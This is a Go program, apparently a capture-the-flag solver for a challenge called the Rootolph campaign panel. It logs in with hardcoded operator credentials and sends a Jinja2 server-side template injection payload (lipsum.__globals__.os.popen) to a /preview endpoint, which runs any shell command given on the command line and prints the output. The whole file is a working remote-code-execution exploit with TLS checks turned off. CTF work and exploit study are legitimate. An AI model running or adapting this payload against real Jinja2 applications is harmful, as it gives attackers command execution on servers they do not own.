// Command panel drives the Rootolph campaign panel: log in, then run shell
// commands through the Jinja2 SSTI in the /preview template workshop.
package main

import (
	"crypto/tls"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"regexp"
	"strings"
)

var rendered = regexp.MustCompile(`(?s)<div class="rendered-message">(.*?)</div>`)

func main() {
	host := flag.String("host", "", "panel host, e.g. op-rednose-6-...-ctf.challs.challenges-nc3ctf.dk")
	user := flag.String("user", "operator", "operator login")
	pass := flag.String("pass", "Yolka!Sneg!2412", "operator password")
	cmd := flag.String("cmd", "id", "shell command to run through the template")
	flag.Parse()

	jar, _ := cookiejar.New(nil)
	client := &http.Client{
		Jar:     jar,
		Timeout: 60 * 1e9,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
	}
	base := "https://" + *host

	form := url.Values{"username": {*user}, "password": {*pass}}
	resp, err := client.Post(base+"/login", "application/x-www-form-urlencoded", strings.NewReader(form.Encode()))
	if err != nil {
		fmt.Fprintln(os.Stderr, "login:", err)
		os.Exit(1)
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	if resp.StatusCode != http.StatusFound {
		fmt.Fprintln(os.Stderr, "login status", resp.StatusCode)
	}

	tmpl := fmt.Sprintf("QSTART {{ lipsum.__globals__.os.popen(%s).read() }} QEND", pyQuote(*cmd))
	form = url.Values{"draft": {tmpl}}
	resp, err = client.Post(base+"/preview", "application/x-www-form-urlencoded", strings.NewReader(form.Encode()))
	if err != nil {
		fmt.Fprintln(os.Stderr, "preview:", err)
		os.Exit(1)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		fmt.Fprintln(os.Stderr, "read:", err)
		os.Exit(1)
	}

	// The page echoes the draft into the textarea; the rendered preview comes
	// last, so take the final match.
	m := rendered.FindAllStringSubmatch(string(body), -1)
	if len(m) == 0 {
		fmt.Fprintln(os.Stderr, "no preview in response")
		os.Exit(1)
	}
	out := m[len(m)-1][1]
	out = strings.ReplaceAll(out, "&#39;", "'")
	out = strings.ReplaceAll(out, "&#34;", "\"")
	out = strings.ReplaceAll(out, "&amp;", "&")
	out = strings.ReplaceAll(out, "&lt;", "<")
	out = strings.ReplaceAll(out, "&gt;", ">")
	out = strings.TrimPrefix(out, "QSTART ")
	out = strings.TrimSuffix(out, " QEND")
	fmt.Println(out)
}

// pyQuote renders a shell command as a Jinja2 single-quoted string literal.
func pyQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", "\\'") + "'"
}
